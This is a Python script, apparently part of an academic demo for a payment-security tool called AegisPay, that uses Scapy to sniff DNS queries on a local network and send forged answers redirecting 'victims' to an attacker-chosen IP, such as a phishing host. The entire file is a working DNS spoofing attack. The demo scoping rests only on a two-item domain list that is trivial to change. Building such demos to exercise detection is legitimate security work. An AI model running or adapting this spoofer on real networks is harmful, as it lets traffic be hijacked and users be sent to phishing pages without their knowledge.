#!/usr/bin/env python3
"""
AegisPay Demo - Standalone DNS Spoofer (Scapy)

Educational implementation of DNS spoofing for the academic demo.
Listens for DNS queries for aegispay.local and replies with the
attacker IP, while AegisPay's detection engine catches it.

USAGE (from Kali VM, same network as target):
    sudo python3 dns_spoof.py --iface wlan0 --redirect-to <attacker_ip>

The attacker IP can be the Kali VM's own IP (to host a phishing page)
or any other address. For the demo, point it at a different IP than
the legitimate one so AegisPay's DoH cross-check detects the lie.
"""
import argparse
import sys

try:
    from scapy.all import sniff, send, DNS, DNSQR, DNSRR, IP, UDP
except ImportError:
    print("[!] scapy not installed. Run: sudo pip install scapy")
    sys.exit(1)


SPOOFED_DOMAINS = [b'aegispay.local.', b'api.aegispay.local.']


def make_handler(redirect_ip: str):
    def handle(pkt):
        if not pkt.haslayer(DNSQR):
            return
        qname = pkt[DNSQR].qname
        if qname not in SPOOFED_DOMAINS:
            return

        spoof = (
            IP(dst=pkt[IP].src, src=pkt[IP].dst) /
            UDP(dport=pkt[UDP].sport, sport=53) /
            DNS(
                id=pkt[DNS].id,
                qr=1, aa=1, qd=pkt[DNS].qd,
                an=DNSRR(rrname=qname, ttl=10, rdata=redirect_ip)
            )
        )
        send(spoof, verbose=0)
        print(f"[+] Spoofed {qname.decode()} -> {redirect_ip} "
              f"(victim: {pkt[IP].src})")
    return handle


def main():
    p = argparse.ArgumentParser(description="DNS spoofer for AegisPay demo")
    p.add_argument('--iface', default='wlan0', help='Network interface')
    p.add_argument('--redirect-to', required=True,
                   help='IP to send victims to instead of the real one')
    args = p.parse_args()

    print(f"[*] Listening on {args.iface}, "
          f"spoofing aegispay.local -> {args.redirect_to}")
    print(f"[*] Press Ctrl+C to stop")

    sniff(
        iface=args.iface,
        filter='udp port 53',
        prn=make_handler(args.redirect_to),
        store=0
    )


if __name__ == '__main__':
    if not __import__('os').geteuid() == 0:
        print("[!] Must run as root: sudo python3 dns_spoof.py ...")
        sys.exit(1)
    main()
